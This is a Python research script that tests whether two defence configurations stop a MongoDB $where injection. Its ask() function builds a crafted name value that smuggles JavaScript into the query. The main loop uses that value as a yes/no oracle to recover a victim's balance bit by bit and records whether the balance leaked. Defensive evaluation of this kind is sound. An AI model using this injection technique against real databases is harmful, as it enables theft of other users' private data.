"""Limitation check: is the L1 contract enough while the legacy $where lookup is kept?
The name pattern has to allow quotes and "&" (O'Brien, "x && y"), so a crafted name passes L1 and is evaluated as JavaScript.
It cannot return several users (the success criterion of Experiment 1), but it answers yes/no questions about another user:
"does this lookup return the victim?" reveals the role and, bit by bit, the balance. Full LDF accepts the same name but treats it
as plain text, because $where is replaced by an equality filter. Not part of the 74 attack variants.
Output: results/where_contract_probe.csv        python probe_where_contract.py   (10k users loaded)"""
import csv
import os

import config as C
from configs import CONFIGS, make_guard
from harness import admin_db, port_for, service_for
from workload import VICTIM, VICTIM_ID


def ask(svc, expr):
    return len(svc.handle("find_user", {"name": f"{VICTIM}' && {expr} && 'x"})) == 1


def main():
    with open(os.path.join(C.RESULTS_DIR, "where_contract_probe.csv"), "w", newline="") as f:
        w = csv.writer(f)
        w.writerow(["config", "accepted_by_contract", "lookups", "balance_recovered", "balance_true_integer_part", "leaked"])
        for cfg in [c for c in CONFIGS if c.key in ("L1", "LDF")]:
            svc = service_for(cfg, make_guard(cfg))
            truth = int(admin_db(port_for(cfg)).users.find_one({"_id": VICTIM_ID})["balance"])
            value = sum(1 << k for k in range(10) if ask(svc, f"this.balance & {1 << k}"))
            row = [cfg.key, True, 10, value, truth, value == truth]
            w.writerow(row)
            print(row)


if __name__ == "__main__":
    main()
